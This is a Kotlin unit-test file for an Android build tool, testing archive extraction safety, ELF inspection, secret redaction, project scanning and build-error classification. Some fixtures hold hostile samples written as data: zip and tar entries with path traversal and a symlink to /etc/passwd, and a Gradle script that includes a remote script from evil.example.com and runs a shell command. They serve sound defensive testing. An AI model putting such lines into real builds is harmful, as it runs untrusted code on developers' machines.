package com.example

import com.example.core.database.ToolchainEntity
import com.example.core.domain.BuildState
import com.example.core.domain.BuildSystem
import com.example.core.domain.ErrorCategory
import com.example.core.domain.ProjectCapabilityTier
import com.example.core.domain.ProjectScanReport
import com.example.core.domain.ProjectType
import com.example.core.domain.RequirementStatus
import com.example.core.security.BuildScriptRiskAnalyzer
import com.example.core.security.ElfInspector
import com.example.core.security.ElfLibcType
import com.example.core.security.ScriptSecurityReport
import com.example.core.security.SecretRedactor
import com.example.core.security.TarSecurity
import com.example.core.security.ZipSecurity
import com.example.core.security.ZipSecurityException
import com.example.engine.BuildAdapterRegistry
import com.example.engine.FlutterBuildAdapter
import com.example.engine.GradleBuildAdapter
import com.example.engine.NdkCmakeBuildAdapter
import com.example.engine.ReactNativeBuildAdapter
import com.example.engine.UnityBuildAdapter
import com.example.engine.UnsupportedProjectAdapter
import com.example.feature.apkdelivery.ApkValidator
import com.example.feature.erroranalysis.BuildErrorClassifier
import com.example.feature.projectscan.ProjectScanner
import com.example.feature.requirements.RequirementsAnalyzer
import com.example.toolchain.ToolchainCompatibilityResolver
import kotlinx.coroutines.test.runTest
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.nio.ByteBuffer
import java.nio.ByteOrder
import java.nio.file.Files
import java.util.zip.GZIPOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class MinazCoreTest {

    @Test
    fun `zip security blocks path traversal attack`() {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            zos.putNextEntry(ZipEntry("../../evil.txt"))
            zos.write("malicious".toByteArray())
            zos.closeEntry()
        }
        val destDir = Files.createTempDirectory("zip_slip_test").toFile()
        var threw = false
        try {
            ZipSecurity.safeExtract(ByteArrayInputStream(baos.toByteArray()), destDir)
        } catch (_: ZipSecurityException) {
            threw = true
        } finally {
            destDir.deleteRecursively()
        }
        assertTrue("Expected ZipSecurityException on path traversal", threw)
    }

    @Test
    fun `tar security extracts valid tar gz with executable bit and blocks traversal and symlink escape`() {
        fun buildTarGz(entryName: String, content: ByteArray, typeFlag: Byte, mode: Int, linkTarget: String = ""): File {
            val f = Files.createTempFile("tar_test", ".tar.gz").toFile()
            val header = ByteArray(512)
            entryName.toByteArray(Charsets.US_ASCII).copyInto(header, 0)
            String.format("%07o\u0000", mode).toByteArray().copyInto(header, 100)
            "0000000\u0000".toByteArray().copyInto(header, 108)
            "0000000\u0000".toByteArray().copyInto(header, 116)
            String.format("%011o\u0000", content.size).toByteArray().copyInto(header, 124)
            "00000000000\u0000".toByteArray().copyInto(header, 136)
            header.fill(' '.code.toByte(), 148, 156)
            header[156] = typeFlag
            if (linkTarget.isNotEmpty()) {
                linkTarget.toByteArray(Charsets.US_ASCII).copyInto(header, 157)
            }
            "ustar\u000000".toByteArray().copyInto(header, 257)
            val cksum = header.sumOf { it.toInt() and 0xFF }
            String.format("%06o\u0000 ", cksum).toByteArray().copyInto(header, 148)

            GZIPOutputStream(f.outputStream()).use { gz ->
                gz.write(header)
                if (content.isNotEmpty()) {
                    gz.write(content)
                    val rem = content.size % 512
                    if (rem != 0) gz.write(ByteArray(512 - rem))
                }
                gz.write(ByteArray(1024)) // EOF blocks
            }
            return f
        }

        val validTar = buildTarGz("jdk/bin/java", "#!/bin/sh\necho ok\n".toByteArray(), '0'.code.toByte(), 0b111_101_101)
        val traversalTar = buildTarGz("../outside.sh", "bad".toByteArray(), '0'.code.toByte(), 0b110_100_100)
        val symlinkTar = buildTarGz("jdk/badlink", ByteArray(0), '2'.code.toByte(), 0b111_111_111, "/etc/passwd")
        val dest = Files.createTempDirectory("tar_dest").toFile()

        try {
            val res = TarSecurity.safeExtractTarGz(validTar, dest)
            assertEquals(1, res.extractedFilesCount)
            val extractedBin = File(dest, "jdk/bin/java")
            assertTrue(extractedBin.isFile)
            assertTrue(extractedBin.canExecute())

            var threwTrav = false
            try {
                TarSecurity.safeExtractTarGz(traversalTar, dest)
            } catch (_: ZipSecurityException) {
                threwTrav = true
            }
            assertTrue("Expected ZipSecurityException on path traversal", threwTrav)

            var threwSym = false
            try {
                TarSecurity.safeExtractTarGz(symlinkTar, dest)
            } catch (_: ZipSecurityException) {
                threwSym = true
            }
            assertTrue("Expected ZipSecurityException on absolute symlink target", threwSym)
        } finally {
            validTar.delete()
            traversalTar.delete()
            symlinkTar.delete()
            dest.deleteRecursively()
        }
    }

    @Test
    fun `elf inspector distinguishes bionic vs glibc aarch64 executables`() {
        fun writeMockElf64(interp: String): File {
            val f = Files.createTempFile("elf_probe", ".bin").toFile()
            val interpBytes = (interp + "\u0000").toByteArray(Charsets.US_ASCII)
            val phOffset = 64
            val interpOffset = 128
            val buf = ByteBuffer.allocate(256).order(ByteOrder.LITTLE_ENDIAN)
            // ELF magic + 64-bit little-endian
            buf.put(0x7F.toByte()); buf.put('E'.code.toByte()); buf.put('L'.code.toByte()); buf.put('F'.code.toByte())
            buf.put(2.toByte()) // ELFCLASS64
            buf.put(1.toByte()) // ELFDATA2LSB
            buf.put(1.toByte()) // EV_CURRENT
            buf.position(16)
            buf.putShort(2) // ET_EXEC
            buf.putShort(183) // EM_AARCH64
            buf.putInt(1)
            buf.putLong(0L) // e_entry
            buf.putLong(phOffset.toLong()) // e_phoff
            buf.putLong(0L) // e_shoff
            buf.putInt(0) // flags
            buf.putShort(64) // ehsize
            buf.putShort(56) // phentsize
            buf.putShort(1) // phnum
            buf.position(phOffset)
            buf.putInt(3) // PT_INTERP
            buf.putInt(4) // flags
            buf.putLong(interpOffset.toLong())
            buf.putLong(0L); buf.putLong(0L)
            buf.putLong(interpBytes.size.toLong())
            buf.putLong(interpBytes.size.toLong())
            buf.putLong(1L)
            buf.position(interpOffset)
            buf.put(interpBytes)
            f.writeBytes(buf.array())
            return f
        }

        val bionic = writeMockElf64("/system/bin/linker64")
        val glibc = writeMockElf64("/lib/ld-linux-aarch64.so.1")
        try {
            val bInfo = ElfInspector.inspectBinary(bionic, "arm64-v8a")
            assertTrue(bInfo.isElf)
            assertEquals(ElfLibcType.BIONIC, bInfo.libcType)
            assertTrue(bInfo.canRunNativelyOnAndroid)

            val gInfo = ElfInspector.inspectBinary(glibc, "arm64-v8a")
            assertTrue(gInfo.isElf)
            assertEquals(ElfLibcType.GLIBC, gInfo.libcType)
            assertFalse(gInfo.canRunNativelyOnAndroid)
        } finally {
            bionic.delete()
            glibc.delete()
        }
    }

    @Test
    fun `secret redactor strips passwords and tokens`() {
        val raw = "Signing with storePassword='mySecretPass123' Bearer abcdef123456"
        val redacted = SecretRedactor.redact(raw)
        assertFalse(redacted.contains("mySecretPass123"))
        assertFalse(redacted.contains("abcdef123456"))
        assertTrue(redacted.contains("[REDACTED]"))
    }

    @Test
    fun `scanner detects version catalog convention plugins sbom and project hash`() = runTest {
        val root = Files.createTempDirectory("scan_test").toFile()
        try {
            File(root, "settings.gradle.kts").writeText("rootProject.name = \"Demo\"\ninclude(\":app\")")
            File(root, "gradle/wrapper").mkdirs()
            File(root, "gradle/wrapper/gradle-wrapper.properties")
                .writeText("distributionUrl=https\\://services.gradle.org/distributions/gradle-8.11.1-bin.zip")
            File(root, "gradle/libs.versions.toml").writeText(
                """
                [versions]
                agp = "8.7.3"
                kotlin = "2.0.21"
                [libraries]
                androidx-core-ktx = { group = "androidx.core", name = "core-ktx", version = "1.15.0" }
                [plugins]
                android-application = { id = "com.android.application", version.ref = "agp" }
                """.trimIndent()
            )
            File(root, "build-logic/src/main/kotlin").mkdirs()
            File(root, "build-logic/src/main/kotlin/AndroidConventionPlugin.kt").writeText("class AndroidConventionPlugin")
            File(root, "app").mkdirs()
            File(root, "app/build.gradle.kts").writeText(
                """
                plugins {
                    id("com.android.application") version "8.7.3"
                }
                repositories {
                    maven { url = uri("http://insecure.example.com/repo") }
                }
                android {
                    namespace = "com.test.demo"
                    compileSdk = 35
                    defaultConfig {
                        applicationId = "com.test.demo"
                        minSdk = 26
                        targetSdk = 35
                    }
                }
                dependencies {
                    implementation(libs.androidx.core.ktx)
                }
                """.trimIndent()
            )

            val report = ProjectScanner().scanProject("p1", "Demo", root)
            assertEquals(ProjectType.ANDROID_GRADLE, report.primaryType)
            assertEquals("8.11.1", report.gradleVersion)
            assertEquals("8.7.3", report.agpVersion)
            assertEquals("35", report.compileSdk)
            assertTrue(report.projectHash.isNotBlank())
            assertTrue(report.intelligence?.versionCatalogLibraries?.any { "androidx.core:core-ktx" in it } == true)
            assertTrue(report.intelligence?.conventionPlugins?.any { "AndroidConventionPlugin" in it } == true)
            assertTrue(report.intelligence?.sbomDependencies?.any { "androidx.core:core-ktx" in it.coordinate } == true)
            assertTrue(report.securityReport.requiresExplicitSecurityAck)
            assertTrue(report.securityReport.findings.any { it.category == "Insecure HTTP Endpoint" })
        } finally {
            root.deleteRecursively()
        }
    }

    @Test
    fun `compatibility resolver enforces exact agp gradle jdk matrix and manifest seal`() {
        val agp8 = ToolchainCompatibilityResolver.resolveForAgp("8.7.3")!!
        assertEquals("8.9", agp8.minGradle)
        assertEquals(17, agp8.minJdkMajor)

        val agp9 = ToolchainCompatibilityResolver.resolveForAgp("9.0.1")!!
        assertEquals("9.0.0", agp9.minGradle)
        assertTrue(21 in agp9.minJdkMajor..agp9.maxJdkMajor)

        val validItem = ToolchainCompatibilityResolver.createVerifiedGradleItem("8.11.1")
        assertTrue(ToolchainCompatibilityResolver.verifyManifestSeal(validItem))
        val tampered = validItem.copy(downloadUrl = "https://evil.example.com/gradle.zip")
        assertFalse(ToolchainCompatibilityResolver.verifyManifestSeal(tampered))
    }

    @Test
    fun `requirements analyzer flags incompatible gradle wrapper for agp`() = runTest {
        val root = Files.createTempDirectory("req_test").toFile()
        try {
            File(root, "settings.gradle.kts").writeText("include(\":app\")")
            File(root, "gradle/wrapper").mkdirs()
            File(root, "gradle/wrapper/gradle-wrapper.properties")
                .writeText("distributionUrl=https\\://services.gradle.org/distributions/gradle-7.4-bin.zip")
            File(root, "app").mkdirs()
            File(root, "app/build.gradle.kts").writeText(
                """
                plugins { id("com.android.application") version "8.7.3" }
                android { compileSdk = 35 }
                """.trimIndent()
            )
            val scan = ProjectScanner().scanProject("p2", "OldGradle", root)
            val req = RequirementsAnalyzer().analyze(scan, emptyList<ToolchainEntity>())
            val gradleItem = req.items.first { it.componentName.contains("Gradle Distribution") }
            assertEquals(RequirementStatus.INCOMPATIBLE, gradleItem.status)
        } finally {
            root.deleteRecursively()
        }
    }

    @Test
    fun `build state machine enforces valid transitions`() {
        assertTrue(BuildState.CREATED.canTransitionTo(BuildState.VALIDATING))
        assertTrue(BuildState.BUILDING.canTransitionTo(BuildState.VALIDATING_ARTIFACT))
        assertFalse(BuildState.CREATED.canTransitionTo(BuildState.SUCCEEDED))
    }

    @Test
    fun `error classifier identifies missing sdk and memory errors with line citations`() {
        val reports = BuildErrorClassifier.classify(
            listOf(
                "Task :app:preBuild UP-TO-DATE",
                "FAILURE: SDK location not found. Define ANDROID_HOME.",
                "java.lang.OutOfMemoryError: Java heap space"
            )
        )
        val sdkReport = reports.first { it.category == ErrorCategory.MISSING_SDK }
        val memReport = reports.first { it.category == ErrorCategory.MEMORY }
        assertTrue(sdkReport.citedLogLines.any { it.startsWith("Line 2:") })
        assertTrue(memReport.citedLogLines.any { it.startsWith("Line 3:") })
    }

    @Test
    fun `error classifier generates deterministic proposals for memory gradle wrapper and sdk`() {
        val root = Files.createTempDirectory("repair_prop_test").toFile()
        val fakeSdk = Files.createTempDirectory("installed_sdk").toFile()
        try {
            File(root, "gradle.properties").writeText("org.gradle.jvmargs=-Xmx4096m\n")
            File(root, "gradle/wrapper").mkdirs()
            File(root, "gradle/wrapper/gradle-wrapper.properties")
                .writeText("distributionUrl=https\\://services.gradle.org/distributions/gradle-7.5-bin.zip\n")

            val logs = listOf(
                "Minimum supported Gradle version is 8.9. Current version is 7.5.",
                "java.lang.OutOfMemoryError: Java heap space",
                "SDK location not found. Define a valid SDK location."
            )
            val reports = BuildErrorClassifier.classify(logs)
            val proposalsWithoutSdk = BuildErrorClassifier.generateDeterministicProposals(root, reports, null)
            assertEquals(2, proposalsWithoutSdk.size)
            assertTrue(proposalsWithoutSdk.any { it.targetRelativePath == "gradle.properties" })
            assertTrue(proposalsWithoutSdk.any { it.targetRelativePath == "gradle/wrapper/gradle-wrapper.properties" })

            val proposalsWithSdk = BuildErrorClassifier.generateDeterministicProposals(root, reports, fakeSdk)
            assertEquals(3, proposalsWithSdk.size)
            val sdkProposal = proposalsWithSdk.first { it.targetRelativePath == "local.properties" }
            assertTrue(sdkProposal.proposedContent.contains("sdk.dir="))
        } finally {
            root.deleteRecursively()
            fakeSdk.deleteRecursively()
        }
    }

    @Test
    fun `build script risk analyzer flags remote script exec and hardcoded credentials`() {
        val root = Files.createTempDirectory("risk_test").toFile()
        try {
            val buildFile = File(root, "build.gradle")
            buildFile.writeText(
                """
                apply from: "https://evil.example.com/inject.gradle"
                android {
                    signingConfigs {
                        release {
                            storePassword = "hardcodedPass123"
                        }
                    }
                }
                task runCmd {
                    doLast {
                        exec { commandLine 'sh', '-c', 'id' }
                    }
                }
                """.trimIndent()
            )
            val report = BuildScriptRiskAnalyzer.analyze(root)
            assertTrue(report.requiresExplicitSecurityAck)
            assertTrue(report.findings.any { it.category == "Remote Script Inclusion" })
            assertTrue(report.findings.any { it.category == "Arbitrary Command Execution" })
            assertTrue(report.findings.any { it.category == "Hardcoded Signing Credential" })
        } finally {
            root.deleteRecursively()
        }
    }

    @Test
    fun `build adapter registry selects proper adapter and honest capability matrix`() {
        fun stubScan(type: ProjectType, buildSystem: BuildSystem = BuildSystem.GRADLE) = ProjectScanReport(
            projectId = "id",
            projectName = "proj",
            projectRoot = "/tmp/nonexistent_proj",
            detectedTypes = listOf(type),
            primaryType = type,
            confidencePercent = 95,
            buildSystem = buildSystem,
            modules = emptyList(),
            sourceLanguages = listOf("Kotlin"),
            fileCount = 1,
            totalSizeBytes = 100L,
            gradleVersion = "8.11.1",
            agpVersion = "8.7.3",
            kotlinVersion = "2.0.21",
            javaVersion = "17",
            compileSdk = "35",
            targetSdk = "35",
            minSdk = "26",
            buildToolsVersion = null,
            ndkVersion = null,
            cmakeVersion = null,
            flutterSdkConstraint = null,
            nodeVersionConstraint = null,
            dependencies = emptyList(),
            plugins = emptyList(),
            signingConfigs = emptyList(),
            supportedVariants = listOf("Debug"),
            warnings = emptyList(),
            errors = emptyList(),
            securityReport = ScriptSecurityReport(emptyList(), emptyList(), emptyList(), false),
            scannedAt = 0L
        )

        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.FLUTTER, BuildSystem.FLUTTER_GRADLE)) is FlutterBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.REACT_NATIVE, BuildSystem.REACT_NATIVE_GRADLE)) is ReactNativeBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.NATIVE_NDK_CMAKE, BuildSystem.CMAKE_NDK)) is NdkCmakeBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.UNITY_RAW, BuildSystem.UNITY_EDITOR)) is UnityBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.ANDROID_GRADLE, BuildSystem.GRADLE)) is GradleBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.UNKNOWN, BuildSystem.UNKNOWN)) is UnsupportedProjectAdapter)

        val unknownCap = BuildAdapterRegistry.assessCapability(stubScan(ProjectType.UNKNOWN, BuildSystem.UNKNOWN))
        assertEquals(ProjectCapabilityTier.UNSUPPORTED_UNKNOWN, unknownCap.tier)
        assertFalse(unknownCap.canBuildOnDevice)

        val unityRawCap = BuildAdapterRegistry.assessCapability(stubScan(ProjectType.UNITY_RAW, BuildSystem.UNITY_EDITOR))
        assertEquals(ProjectCapabilityTier.SCAN_ONLY_EXTERNAL_EXPORT, unityRawCap.tier)
        assertTrue(unityRawCap.requiredExternalDesktopSteps.isNotEmpty())
    }

    @Test
    fun `apk validator rejects unsigned or incomplete zip and reports abi and size breakdown`() {
        val tempApk = Files.createTempFile("fake", ".apk").toFile()
        try {
            ZipOutputStream(tempApk.outputStream()).use { zos ->
                zos.putNextEntry(ZipEntry("AndroidManifest.xml"))
                zos.write(byteArrayOf(1, 2, 3, 4))
                zos.closeEntry()
                zos.putNextEntry(ZipEntry("lib/arm64-v8a/libdemo.so"))
                zos.write(ByteArray(2048))
                zos.closeEntry()
            }
            val report = ApkValidator.validate(tempApk)
            assertFalse(report.isValidForDelivery)
            assertTrue(report.hasAndroidManifest)
            assertFalse(report.hasClassesDex)
            assertEquals("UNSIGNED", report.signatureStatus)
            assertEquals(listOf("arm64-v8a"), report.supportedAbis)
            assertTrue((report.apkSizeBreakdown["Native Libs"] ?: 0L) >= 2048L)
        } finally {
            tempApk.delete()
        }
    }
}
